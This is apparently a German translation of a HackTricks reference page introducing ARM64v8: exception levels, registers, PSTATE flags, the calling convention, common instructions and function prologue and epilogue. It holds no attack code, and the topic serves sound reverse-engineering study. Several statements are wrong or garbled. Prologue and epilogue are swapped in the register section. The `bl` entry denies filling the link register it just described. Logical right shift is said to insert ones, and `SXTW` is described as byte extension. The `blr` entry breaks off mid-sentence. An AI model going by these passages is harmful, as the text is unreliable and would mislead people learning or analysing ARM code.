# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Einführung in ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Ausnahmestufen – EL (ARM64v8)**

In der Armv8-Architektur legen Ausnahmestufen (ELs) die Berechtigungen und die Ausführungsumgebung fest. Die Architektur definiert vier Stufen, von EL0 bis EL3, wobei ein bestimmtes System nicht unbedingt jede Stufe so verwenden muss, wie es ein allgemeines Beispiel beschreibt. <sup>[[5]](#references)</sup>

1. **EL0 – Benutzermodus**:
   - Dies ist die Stufe mit den geringsten Berechtigungen und dient zum Ausführen gewöhnlichen Anwendungscodes.
   - Anwendungen, die auf EL0 ausgeführt werden, sind voneinander und von der Systemsoftware isoliert, was die Sicherheit und Stabilität erhöht.
2. **EL1 – Kernelmodus des Betriebssystems**:
   - Die meisten Betriebssystemkerne werden auf dieser Stufe ausgeführt.
   - EL1 verfügt über mehr Berechtigungen als EL0 und kann auf Systemressourcen zugreifen, unterliegt jedoch einigen Einschränkungen, die die Integrität des Systems gewährleisten. Der Wechsel von EL0 zu EL1 erfolgt mit der SVC-Instruktion.
3. **EL2 – Hypervisor-Modus**:
   - Diese Stufe wird für die Virtualisierung verwendet. Ein auf EL2 ausgeführter Hypervisor kann mehrere Betriebssysteme verwalten, die jeweils auf ihrer eigenen EL1 auf derselben physischen Hardware laufen.
   - EL2 bietet Funktionen zur Isolierung und Steuerung virtualisierter Umgebungen.
   - Daher können Virtualisierungsanwendungen wie Parallels das `hypervisor.framework` verwenden, um mit EL2 zu interagieren und virtuelle Maschinen auszuführen, ohne Kernel-Erweiterungen zu benötigen.
   - Für den Wechsel von EL1 zu EL2 wird die `HVC`-Instruktion verwendet.
4. **EL3 – Secure-Monitor-Modus**:
   - Dies ist die Stufe mit den höchsten Berechtigungen und wird häufig für den sicheren Startvorgang und vertrauenswürdige Ausführungsumgebungen verwendet.
   - EL3 kann Zugriffe zwischen sicheren und nicht sicheren Zuständen verwalten und steuern (etwa beim sicheren Startvorgang, bei einem vertrauenswürdigen Betriebssystem usw.).
   - Wenn diese Schnittstelle implementiert ist, fordert die Software mit der `SMC`-Instruktion (Secure Monitor Call) den Wechsel zum Secure Monitor an.
   - In älteren Materialien zur Apple-Sicherheit wurde häufig **Kernel Patch Protection (KPP)** zusammen mit der Durchsetzung von Schutzmaßnahmen auf privilegierter Monitorebene behandelt. Das ist als historischer Kontext hilfreich, doch die pauschalen Behauptungen, Apple verwende EL3 nicht mehr oder jede Apple-Plattform implementiere KPP auf EL3, lassen sich nicht auf alle Generationen übertragen. In der aktuellen Apple-Dokumentation werden stattdessen Schutzmechanismen wie Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM und TXM beschrieben; überprüfen Sie das analysierte SoC und die Betriebssystemversion. <sup>[[6]](#references)</sup>

Die Verwendung dieser Stufen ermöglicht eine strukturierte und sichere Verwaltung verschiedener Systemaspekte – von Benutzeranwendungen bis hin zur Systemsoftware mit den höchsten Berechtigungen. Der Ansatz von ARMv8 für Berechtigungsstufen trägt dazu bei, verschiedene Systemkomponenten wirksam voneinander zu isolieren und dadurch die Sicherheit und Robustheit des Systems zu erhöhen.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Register (ARM64v8)**

ARM64 verfügt über **31 Allzweckregister**, die von `x0` bis `x30` nummeriert sind. Jedes kann einen **64-Bit** -Wert (8 Byte) speichern. Bei 32-Bit-Operationen werden dieselben Register als `w0` bis `w30` adressiert. <sup>[[5]](#references)</sup>

1. **`x0`** bis **`x7`** – Diese werden typischerweise als temporäre Register und zur Übergabe von Parametern an Unterprogramme verwendet.
   - **`x0`** enthält außerdem den Rückgabewert einer Funktion.
2. **`x8`** – Im Linux-Kernel wird `x8` als Systemaufrufnummer für die Anweisung `svc` verwendet. **In macOS wird stattdessen x16 verwendet!**
3. **`x9`** bis **`x15`** – Weitere temporäre Register, die häufig für lokale Variablen verwendet werden.
4. **`x16`** und **`x17`** – **Register für prozedurinterne Aufrufe**. Temporäre Register für unmittelbare Werte. Sie werden auch für indirekte Funktionsaufrufe und PLT-Stubs (Procedure Linkage Table) verwendet.
   - **`x16`** wird in **macOS** als **Systemaufrufnummer** für die Anweisung **`svc`** verwendet.
5. **`x18`** – **Plattformregister**. Es kann als Allzweckregister verwendet werden, ist auf manchen Plattformen jedoch für plattformspezifische Zwecke reserviert: als Zeiger auf den Thread-Umgebungsblock des aktuellen Threads unter Windows oder auf die Struktur der aktuell **ausgeführten Aufgabe im Linux-Kernel**.
6. **`x19`** bis **`x28`** – Diese Register müssen vom aufgerufenen Funktionscode erhalten bleiben. Eine Funktion muss ihre Werte für den Aufrufer bewahren. Daher werden sie auf dem Stack gespeichert und vor der Rückkehr zum Aufrufer wiederhergestellt.
7. **`x29`** – **Frame-Pointer** zur Nachverfolgung des Stack-Frames. Wenn beim Aufruf einer Funktion ein neuer Stack-Frame erstellt wird, wird das Register **`x29`** **auf dem Stack gespeichert** , und die Adresse des **neuen** Frame-Pointers ist (die Adresse von **`sp`** ) und wird **in diesem Register gespeichert**.
   - Dieses Register kann auch als **Allzweckregister** verwendet werden, obwohl es üblicherweise als Verweis auf **lokale Variablen** dient.
8. **`x30`** oder **`lr`** – **Link-Register** . Es enthält die **Rücksprungadresse** , wenn eine Anweisung `BL` (Branch with Link) oder `BLR` (Branch with Link to Register) ausgeführt wird, indem der Wert von **`pc`** in diesem Register gespeichert wird.
   - Es kann auch wie jedes andere Register verwendet werden.
   - Wenn die aktuelle Funktion eine neue Funktion aufrufen und dadurch `lr` überschreiben wird, speichert sie es zu Beginn auf dem Stack. Dies ist der Epilog (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> `fp` und `lr` speichern, Speicherplatz schaffen und einen neuen `fp` festlegen) und stellt es am Ende wieder her. Dies ist der Prolog (`ldp x29, x30, [sp], #48; ret` -> `fp` und `lr` wiederherstellen und zurückkehren).
9. **`sp`** – **Stack-Pointer**, der die oberste Position des Stacks nachverfolgt.
   - Der Wert von **`sp`** muss stets mindestens an einer **Quadword** -**Grenze** ausgerichtet sein, andernfalls kann eine Ausrichtungs-Ausnahme auftreten.
10. **`pc`** – **Programmzähler**, der auf die nächste Anweisung zeigt. Dieses Register kann nur durch das Auslösen von Ausnahmen, die Rückkehr aus Ausnahmen und Sprünge aktualisiert werden. Die einzigen gewöhnlichen Anweisungen, die dieses Register lesen können, sind Branch-with-Link-Anweisungen (BL, BLR), die die Adresse von **`pc`** in **`lr`** (Link-Register) speichern.
11. **`xzr`** – **Nullregister**. Wird auch als **`wzr`** in der **32**-Bit-Registerform bezeichnet. Kann verwendet werden, um einfach den Wert null abzurufen (häufige Operation) oder Vergleiche mit **`subs`** durchzuführen, etwa **`subs XZR, Xn, #10`** , wobei die resultierenden Daten nirgendwo gespeichert werden (in **`xzr`**).

Die Register **`Wn`** sind die **32-Bit** -Version des Registers **`Xn`** .

> [!TIP]
> Die Register X0 bis X18 sind flüchtig, das heißt, ihre Werte können durch Funktionsaufrufe und Interrupts geändert werden. Die Register X19 bis X28 sind dagegen nicht flüchtig; ihre Werte müssen also über Funktionsaufrufe hinweg erhalten bleiben („vom Aufgerufenen gesichert“).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>SIMD- und Gleitkommaregister

Außerdem gibt es weitere **32 Register mit einer Breite von 128 Bit** , die für optimierte SIMD-Operationen (Single Instruction Multiple Data) und Gleitkommaoperationen verwendet werden können. Diese werden Vn-Register genannt, können aber auch mit **64** Bit, **32** Bit, **16** Bit und **8** Bit arbeiten und heißen dann **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** und **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Systemregister

**Es gibt Hunderte von Systemregistern**, auch Spezialregister (SPRs) genannt. Sie dienen der **Überwachung** und **Steuerung** des Verhaltens von **Prozessoren** .\
Sie können nur mit den dafür vorgesehenen Spezialinstruktionen **`mrs`** und **`msr`** gelesen oder beschrieben werden.

Die Spezialregister **`TPIDR_EL0`** und **`TPIDDR_EL0`** tauchen beim Reverse Engineering häufig auf. Das Suffix `EL0` gibt die **niedrigste Ausnahmeebene** an, von der aus auf das Register zugegriffen werden kann (in diesem Fall ist EL0 die reguläre Ausnahmeebene, also die Berechtigungsstufe, auf der normale Programme ausgeführt werden).\
Sie werden häufig verwendet, um die **Basisadresse des Thread-lokalen Speichers** zu speichern. Normalerweise können Programme, die in EL0 ausgeführt werden, das erste Register lesen und beschreiben. Auf das zweite kann von EL0 aus zugegriffen und von EL1 aus (etwa durch den Kernel) geschrieben werden.

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** enthält Felder zum Prozessorzustand. Bei einer Ausnahme wird der relevante Zustand in **`SPSR_ELx`** gespeichert, wobei `x` die Ausnahmeebene bezeichnet, die die Ausnahme behandelt. So kann der Zustand bei der Rückkehr wiederhergestellt werden.\
Folgende Felder sind zugänglich:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Die Bedingungsflags **`N`**, **`Z`**, **`C`** und **`V`** :
  - **`N`** bedeutet, dass die Operation ein negatives Ergebnis geliefert hat.
  - **`Z`** bedeutet, dass die Operation null ergeben hat.
  - **`C`** bedeutet, dass bei der Operation ein Übertrag aufgetreten ist.
  - **`V`** bedeutet, dass die Operation einen vorzeichenbehafteten Überlauf ergeben hat:
    - Die Summe zweier positiver Zahlen ergibt ein negatives Ergebnis.
    - Die Summe zweier negativer Zahlen ergibt ein positives Ergebnis.
    - Bei der Subtraktion, wenn eine große negative Zahl von einer kleineren positiven Zahl subtrahiert wird (oder umgekehrt) und das Ergebnis nicht im Wertebereich der vorgegebenen Bitbreite dargestellt werden kann.
    - Offensichtlich weiß der Prozessor nicht, ob die Operation vorzeichenbehaftet ist oder nicht. Daher prüft er bei den Operationen die Flags C und V und zeigt an, ob ein Übertrag aufgetreten ist, falls die Operation vorzeichenbehaftet oder vorzeichenlos war.

> [!WARNING]
> Nicht alle Anweisungen aktualisieren diese Flags. Einige, wie **`CMP`** oder **`TST`** , tun das, und andere mit einem s-Suffix wie **`ADDS`** tun dies ebenfalls.

- Das aktuelle **Registerbreiten-Flag (`nRW`)**: Wenn das Flag den Wert 0 enthält, wird das Programm nach der Wiederaufnahme im Ausführungszustand AArch64 ausgeführt.
- Die aktuelle **Ausnahmestufe** (**`EL`**): Ein reguläres Programm, das in EL0 ausgeführt wird, hat den Wert 0.
- Das **Single-Stepping-** Flag (**`SS`**): Wird von Debuggern verwendet, um einzelne Schritte auszuführen, indem das SS-Flag innerhalb von **`SPSR_ELx`** durch eine Ausnahme auf 1 gesetzt wird. Das Programm führt einen Schritt aus und löst eine Single-Step-Ausnahme aus.
- Das **Flag für den illegalen Ausnahmezustand** (**`IL`**): Es wird gesetzt, wenn privilegierte Software einen ungültigen Wechsel der Ausnahmestufe durchführt. Dieses Flag wird auf 1 gesetzt und der Prozessor löst eine Ausnahme aufgrund eines illegalen Zustands aus.
- Die **`DAIF`** -Flags: Mit diesen Flags kann ein privilegiertes Programm bestimmte externe Ausnahmen gezielt maskieren.
  - Wenn **`A`** den Wert 1 hat, werden **asynchrone Abbrüche** ausgelöst. Mit **`I`** wird die Reaktion auf externe Hardware-**Interruptanforderungen** (IRQs) konfiguriert. F bezieht sich auf **schnelle Interruptanforderungen** (FIRs).
- Die **Stack-Pointer-Auswahlflags** (**`SPS`**): Privilegierte Programme, die in EL1 oder höher ausgeführt werden, können zwischen ihrem eigenen Stack-Pointer-Register und dem des User-Modells wechseln (z. B. zwischen `SP_EL1` und `EL0`). Dieser Wechsel erfolgt durch Schreiben in das spezielle Register **`SPSel`** . Dies ist aus EL0 nicht möglich.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Aufrufkonvention (ARM64v8)**

Gemäß der ARM64-Aufrufkonvention werden die **ersten acht Parameter** einer Funktion in den Registern **`x0` bis `x7`** übergeben. **Weitere** Parameter werden auf dem **Stack** übergeben. Der **Rückgabewert** wird im Register **`x0`** oder bei einer Länge von **128 Bit** auch in **`x1`** zurückgegeben. Die Register **`x19`** bis **`x30`** sowie **`sp`** müssen über Funktionsaufrufe hinweg **erhalten bleiben** .

Wenn Sie eine Funktion in Assembler lesen, achten Sie auf den **Funktionsprolog und das Funktionsepilog**. Der **Prolog** umfasst üblicherweise das **Sichern des Frame-Pointers (`x29`)**, das **Einrichten** eines **neuen Frame-Pointers** und das **Reservieren von Stack-Speicher**. Das **Epilog** umfasst üblicherweise das **Wiederherstellen des gesicherten Frame-Pointers** und die **Rückkehr** aus der Funktion.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Aufrufkonvention in Swift

Swift hat eine eigene **Aufrufkonvention**, die unter [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64) zu finden ist.

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Häufige Anweisungen (ARM64v8)**

ARM64-Anweisungen haben im Allgemeinen das **Format `opcode dst, src1, src2`**, wobei **`opcode`** die auszuführende **Operation** ist (z. B. `add`, `sub`, `mov` usw.), **`dst`** das **Zielregister** ist, in dem das Ergebnis gespeichert wird, und **`src1`** und **`src2`** die **Quellregister** sind. Anstelle von Quellregistern können auch unmittelbare Werte verwendet werden.

- **`mov`**: Einen Wert von einem **Register** in ein anderes **verschieben** .
  - Beispiel: `mov x0, x1` — Dadurch wird der Wert von `x1` nach `x0` verschoben.
- **`ldr`**: Einen Wert aus dem **Speicher** in ein **Register** **laden** .
  - Beispiel: `ldr x0, [x1]` — Dadurch wird ein Wert aus dem Speicher an der von `x1` angegebenen Adresse in `x0` geladen.
  - **Offset-Modus**: Ein Offset, der den Ursprungzeiger beeinflusst, wird beispielsweise wie folgt angegeben:
    - `ldr x2, [x1, #8]`, dabei wird der Wert von x1 + 8 in x2 geladen
    - `ldr x2, [x0, x1, lsl #2]`, dabei wird in x2 ein Element aus dem Array x0 von der Position x1 (Index) \* 4 geladen
  - **Vorindizierter Modus**: Dabei werden Berechnungen auf den Ursprung angewendet, das Ergebnis ermittelt und der neue Ursprung ebenfalls am Ursprung gespeichert.
    - `ldr x2, [x1, #8]!`, dabei wird `x1 + 8` in `x2` geladen und das Ergebnis von `x1 + 8` in x1 gespeichert
    - `str lr, [sp, #-4]!`, Das Link-Register in sp speichern und das Register sp aktualisieren
  - **Nachindizierter Modus**: Dies funktioniert wie der vorherige Modus, aber die Speicheradresse wird zuerst angesprochen und dann der Offset berechnet und gespeichert.
    - `ldr x0, [x1], #8`, `x1` in `x0` laden und x1 mit `x1 + 8` aktualisieren
  - **PC-relative Adressierung**: In diesem Fall wird die zu ladende Adresse relativ zum PC-Register berechnet.
    - `ldr x1, =_start`, Dadurch wird die Adresse, an der das Symbol `_start` beginnt, relativ zum aktuellen PC in x1 geladen.
- **`str`**: Einen Wert aus einem **Register** in den **Speicher** **schreiben** .
  - Beispiel: `str x0, [x1]` — Dadurch wird der Wert in `x0` an der von `x1` angegebenen Speicheradresse gespeichert.
- **`ldp`**: **Registerpaar laden**. Diese Anweisung **lädt zwei Register** aus **aufeinanderfolgenden Speicheradressen** . Die Speicheradresse wird üblicherweise gebildet, indem ein Offset zum Wert in einem anderen Register addiert wird.
  - Beispiel: `ldp x0, x1, [x2]` — Dabei werden `x0` und `x1` aus den Speicheradressen `x2` bzw. `x2 + 8` geladen.
- **`stp`**: **Registerpaar speichern**. Diese Anweisung **speichert zwei Register** an **aufeinanderfolgenden Speicheradressen** . Die Speicheradresse wird üblicherweise gebildet, indem ein Offset zum Wert in einem anderen Register addiert wird.
  - Beispiel: `stp x0, x1, [sp]` — Damit werden `x0` und `x1` jeweils an den Speicherstellen `sp` und `sp + 8` gespeichert.
  - `stp x0, x1, [sp, #16]!` — Damit werden `x0` und `x1` jeweils an den Speicherstellen `sp+16` und `sp + 24` gespeichert und `sp` auf `sp+16` aktualisiert.
- **`add`**: **Addieren** Sie die Werte zweier Register und speichern Sie das Ergebnis in einem Register.
  - Syntax: add(s) Xn1, Xn2, Xn3 | #imm, \[Verschiebung #N | RRX]
    - Xn1 -> Ziel
    - Xn2 -> Operand 1
    - Xn3 | #imm -> Operand 2 (Register oder unmittelbarer Wert)
    - \[shift #N | RRX] -> Eine Verschiebung ausführen oder RRX aufrufen
  - Beispiel: `add x0, x1, x2` — Dabei werden die Werte in `x1` und `x2` addiert und das Ergebnis in `x0` gespeichert.
  - `add x5, x5, #1, lsl #12` — Das entspricht 4096 (eine 1 wird 12-mal verschoben) -> 1 0000 0000 0000 0000
  - **`adds`** Dies führt eine `add`-Operation aus und aktualisiert die Flags.
- **`sub`**: **Subtrahieren** Sie die Werte zweier Register und speichern Sie das Ergebnis in einem Register.
  - Siehe die **Syntax** von **`add`** .
  - Beispiel: `sub x0, x1, x2` — Dabei wird der Wert in `x2` vom Wert in `x1` subtrahiert und das Ergebnis in `x0` gespeichert.
  - **`subs`** Dies entspricht sub, aktualisiert jedoch die Flags.
- **`mul`**: **Multiplizieren** Sie die Werte von **zwei Registern** und speichern Sie das Ergebnis in einem Register.
  - Beispiel: `mul x0, x1, x2` — Dabei werden die Werte in `x1` und `x2` multipliziert und das Ergebnis in `x0` gespeichert.
- **`div`**: **Dividieren** Sie den Wert eines Registers durch den eines anderen und speichern Sie das Ergebnis in einem Register.
  - Beispiel: `div x0, x1, x2` — Dabei wird der Wert in `x1` durch `x2` geteilt und das Ergebnis in `x0` gespeichert.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Logische Linksverschiebung**: Am Ende Nullen hinzufügen und die übrigen Bits nach vorne verschieben (Multiplikation mit 2 hoch n).
  - **Logische Rechtsverschiebung**: Am Anfang Einsen hinzufügen und die übrigen Bits nach hinten verschieben (Division durch 2 hoch n bei vorzeichenlosen Werten).
  - **Arithmetische Rechtsverschiebung**: Wie **`lsr`**, aber statt Nullen werden **Einsen hinzugefügt** , wenn das höchstwertige Bit 1 ist (Division durch 2 hoch n bei vorzeichenbehafteten Werten).
  - **Rechtsrotation**: Wie **`lsr`** , aber die rechts entfernten Bits werden links angefügt.
  - **Rechtsrotation mit Erweiterung**: Wie **`ror`**, jedoch dient das Carry-Flag als „höchstwertiges Bit“. Das Carry-Flag wird also an Bit 31 verschoben und das entfernte Bit in das Carry-Flag übernommen.
- **`bfm`**: **Bitfeldverschiebung**, diese Operationen **kopieren Bits `0...n`** aus einem Wert und platzieren sie an den Positionen **`m..m+n`**. **`#s`** gibt die Position des **linkesten Bits** an und **`#r`** die **Rechtsrotationsweite**.
  - Bitfeldverschiebung: `BFM Xd, Xn, #r`
  - Vorzeichenbehaftete Bitfeldverschiebung: `SBFM Xd, Xn, #r, #s`
  - Vorzeichenlose Bitfeldverschiebung: `UBFM Xd, Xn, #r, #s`
- **Bitfeld extrahieren und einfügen:** Ein Bitfeld aus einem Register kopieren und in ein anderes Register übertragen.
  - **`BFI X1, X2, #3, #4`** 4 Bits aus X2 ab dem 3. Bit in X1 einfügen
  - **`BFXIL X1, X2, #3, #4`** Vier Bits ab dem 3. Bit aus X2 extrahieren und nach X1 kopieren
  - **`SBFIZ X1, X2, #3, #4`** Erweitert 4 Bits aus X2 mit Vorzeichenerweiterung und fügt sie ab Bitposition 3 in X1 ein, wobei die rechten Bits auf null gesetzt werden
  - **`SBFX X1, X2, #3, #4`** Extrahiert 4 Bits ab Bit 3 aus X2, erweitert sie mit Vorzeichenerweiterung und legt das Ergebnis in X1 ab
  - **`UBFIZ X1, X2, #3, #4`** Erweitert 4 Bits aus X2 vorzeichenlos und fügt sie ab Bitposition 3 in X1 ein, wobei die rechten Bits auf null gesetzt werden
  - **`UBFX X1, X2, #3, #4`** Extrahiert 4 Bits ab Bit 3 aus X2 und legt das vorzeichenlos erweiterte Ergebnis in X1 ab.
- **Vorzeichenerweiterung auf X:** Erweitert das Vorzeichen eines Werts (oder fügt in der vorzeichenlosen Variante nur Nullen hinzu), damit damit Operationen ausgeführt werden können:
  - **`SXTB X1, W2`** Erweitert das Vorzeichen eines Bytes **von W2 auf X1** (`W2` ist halb so groß wie `X2`), um die 64 Bit auszufüllen
  - **`SXTH X1, W2`** Erweitert das Vorzeichen einer 16-Bit-Zahl **von W2 auf X1** , um die 64 Bit auszufüllen
  - **`SXTW X1, W2`** Erweitert das Vorzeichen eines Bytes **von W2 auf X1** , um die 64 Bit auszufüllen
  - **`UXTB X1, W2`** Fügt einem Byte **von W2 auf X1** vorzeichenlos Nullen hinzu, um die 64 Bit auszufüllen
- **`extr`:** Extrahiert Bits aus einem angegebenen **konkatenierten Registerpaar**.
  - Beispiel: `EXTR W3, W2, W1, #3` Dabei werden **W1 und W2 konkateniert** , anschließend die Bits **ab Bit 3 von W2 bis zu Bit 3 von W1** entnommen und in W3 gespeichert.
- **`cmp`**: Zwei Register **vergleichen** und die Bedingungsflags setzen. Es ist ein **Alias von `subs`** , bei dem das Zielregister auf das Nullregister gesetzt wird. Nützlich, um festzustellen, ob `m == n` gilt.
  - Es unterstützt dieselbe **Syntax wie `subs`**
  - Beispiel: `cmp x0, x1` — Dadurch werden die Werte in `x0` und `x1` verglichen und die Bedingungsflags entsprechend gesetzt.
- **`cmn`**: **Negative Operanden vergleichen** . In diesem Fall ist es ein **Alias für `adds`** und unterstützt dieselbe Syntax. Nützlich zu wissen, wenn `m == -n` gilt.
- **`ccmp`**: Bedingter Vergleich. Dieser Vergleich wird nur ausgeführt, wenn ein vorheriger Vergleich wahr war, und setzt gezielt die nzcv-Bits.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> Wenn x1 != x2 und x3 < x4 gilt, zu func springen
    - Das liegt daran, dass **`ccmp`** nur ausgeführt wird, wenn der **vorherige `cmp` ein `NE` war**. Andernfalls werden die Bits `nzcv` auf 0 gesetzt (wodurch der Vergleich `blt` nicht erfüllt wird).
    - Dies kann auch als `ccmn` verwendet werden (gleich, aber negativ, wie bei `cmp` im Vergleich zu `cmn`).
- **`tst`**: Prüft, ob bei den verglichenen Werten mindestens ein entsprechendes Bit auf 1 gesetzt ist (funktioniert wie ein ANDS, ohne das Ergebnis irgendwo zu speichern). Nützlich, um ein Register mit einem Wert zu prüfen und festzustellen, ob eines der durch den Wert angegebenen Registerbits auf 1 gesetzt ist.
  - Beispiel: `tst X1, #7` Prüft, ob eines der letzten 3 Bits von X1 auf 1 gesetzt ist
- **`teq`**: XOR-Operation, bei der das Ergebnis verworfen wird
- **`b`**: Unbedingter Sprung
  - Beispiel: `b myFunction`
  - Beachte, dass dadurch die Link-Register nicht mit der Rücksprungadresse befüllt wird (nicht für Unterprogrammaufrufe geeignet, die zurückkehren müssen).
- **`bl`**: **Sprung** mit Link, wird verwendet, um ein **Unterprogramm** **aufzurufen** . Speichert die **Rücksprungadresse in `x30`**.
  - Beispiel: `bl myFunction` — Dadurch wird die Funktion `myFunction` aufgerufen und die Rücksprungadresse in `x30` gespeichert.
  - Beachte, dass dadurch die Link-Register nicht mit der Rücksprungadresse befüllt wird (nicht für Unterprogrammaufrufe geeignet, die zurückkehren müssen).
- **`blr`**: **Sprung** mit Link zu Register, wird verwendet, um ein **Unterprogramm** **aufzurufen** , dessen Ziel in einem **Register angegeben** **Register**. Speichert die Rücksprungadresse in `x30`. (Dies ist
  - Beispiel: `blr x1` — Dadurch wird die Funktion aufgerufen, deren Adresse in `x1` enthalten ist, und die Rücksprungadresse in `x30` gespeichert.
- **`ret`**: **Rückkehr** aus einem **Unterprogramm**, üblicherweise unter Verwendung der Adresse in **`x30`**.
  - Beispiel: `ret` — Dadurch wird mit der Rücksprungadresse in `x30` aus dem aktuellen Unterprogramm zurückgekehrt.
- **`b.<cond>`**: Bedingte Sprünge
  - **`b.eq`**: **Springt bei Gleichheit**, basierend auf der vorherigen `cmp`-Anweisung.
    - Beispiel: `b.eq label` — Wenn die vorherige `cmp`-Anweisung zwei gleiche Werte ermittelt hat, springt dieser Befehl zu `label`.
  - **`b.ne`**: **Springt bei Ungleichheit**. Diese Anweisung prüft die Bedingungsflags (die durch eine vorherige Vergleichsanweisung gesetzt wurden) und springt zu einer Marke oder Adresse, wenn die verglichenen Werte ungleich waren.
    - Beispiel: Nach einer Anweisung `cmp x0, x1`: `b.ne label` — Wenn die Werte in `x0` und `x1` ungleich waren, springt dieser Befehl zu `label`.
- **`cbz`**: **Vergleichen und bei Null verzweigen**. Dieser Befehl vergleicht ein Register mit null und verzweigt, wenn beide gleich sind, zu einem Label oder einer Adresse.
  - Beispiel: `cbz x0, label` — Wenn der Wert in `x0` null ist, springt der Befehl zu `label`.
- **`cbnz`**: **Vergleichen und bei Ungleichheit zu null verzweigen**. Dieser Befehl vergleicht ein Register mit null und verzweigt, wenn die Werte nicht gleich sind, zu einem Label oder einer Adresse.
  - Beispiel: `cbnz x0, label` — Wenn der Wert in `x0` ungleich null ist, springt der Befehl zu `label`.
- **`tbnz`**: Bit testen und bei Ungleichheit zu null verzweigen
  - Beispiel: `tbnz x0, #8, label`
- **`tbz`**: Bit testen und bei Gleichheit mit null verzweigen
  - Beispiel: `tbz x0, #8, label`
- **Bedingte Auswahloperationen**: Das Verhalten dieser Operationen hängt von den Bedingungsbits ab.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Ist die Bedingung wahr, gilt X0 = X1, ist sie falsch, gilt X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Ist die Bedingung wahr, gilt Xd = Xn, ist sie falsch, gilt Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Ist die Bedingung wahr, gilt Xd = Xn + 1, ist sie falsch, gilt Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Ist die Bedingung wahr, gilt Xd = Xn, ist sie falsch, gilt Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Ist die Bedingung wahr, gilt Xd = NOT(Xn), ist sie falsch, gilt Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Ist die Bedingung wahr, gilt Xd = Xn, ist sie falsch, gilt Xd = - Xm
  - `cneg Xd, Xn, cond` -> Ist die Bedingung wahr, gilt Xd = - Xn, ist sie falsch, gilt Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Ist die Bedingung wahr, gilt Xd = 1, ist sie falsch, gilt Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Ist die Bedingung wahr, gilt Xd = \<alle 1>, ist sie falsch, gilt Xd = 0
- **`adrp`**: Die **Seitenadresse eines Symbols berechnen** und in einem Register speichern.
  - Beispiel: `adrp x0, symbol` — Berechnet die Seitenadresse von `symbol` und speichert sie in `x0`.
- **`ldrsw`**: Einen vorzeichenbehafteten **32-Bit** -Wert aus dem Speicher **laden** und auf **64 Bit vorzeichenerweitern** . Dies wird häufig bei SWITCH-Fällen verwendet.
  - Beispiel: `ldrsw x0, [x1]` — Lädt einen vorzeichenbehafteten 32-Bit-Wert aus dem Speicher an der durch `x1` angegebenen Adresse, erweitert das Vorzeichen auf 64 Bit und speichert den Wert in `x0`.
- **`stur`**: **Einen Registerwert an einer Speicherstelle speichern**, wobei ein Offset zu einem anderen Register verwendet wird.
  - Beispiel: `stur x0, [x1, #4]` — Speichert den Wert in `x0` an der Speicheradresse, die 4 Byte über der derzeit in `x1` gespeicherten Adresse liegt.
- **`svc`** : Einen **Systemaufruf** ausführen. Die Abkürzung steht für „Supervisor Call“. Wenn der Prozessor diese Anweisung ausführt, **wechselt er vom Benutzermodus in den Kernelmodus** und springt zu einer bestimmten Speicheradresse, an der sich der Code für die **Behandlung von Systemaufrufen durch den Kernel** befindet.

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Funktionsprolog**

1. **Das Link-Register und den Frame Pointer auf dem Stack sichern**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Den neuen Frame Pointer einrichten**: `mov x29, sp` (richtet den neuen Frame Pointer für die aktuelle Funktion ein)
3. **Bei Bedarf Speicherplatz für lokale Variablen auf dem Stack reservieren** : `sub sp, sp, <size>` (wobei `<size>` die benötigte Anzahl an Bytes ist)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Funktions-Epilog**

1. **Lokale Variablen freigeben (sofern Speicher dafür reserviert wurde)**: `add sp, sp, <size>`
2. **Das Link-Register und den Frame Pointer wiederherstellen**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Zurückkehren**: `ret` (gibt die Kontrolle mithilfe der Adresse im Link-Register an den Aufrufer zurück)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Gängige Speicher-Schutzmechanismen bei ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>AARCH32-Ausführungszustand

Armv8-A unterstützt die Ausführung von 32-Bit-Programmen. **AArch32** kann in einem von **zwei Befehlssätzen** ausgeführt werden: **`A32`** und **`T32`** und kann mithilfe von **`interworking`** zwischen ihnen wechseln.\
**Privilegierte** 64-Bit-Programme können die **Ausführung von 32-Bit** -Programmen planen, indem sie einen Wechsel der Ausnahmeebene zu einer niedriger privilegierten 32-Bit-Ausführungsebene auslösen.\
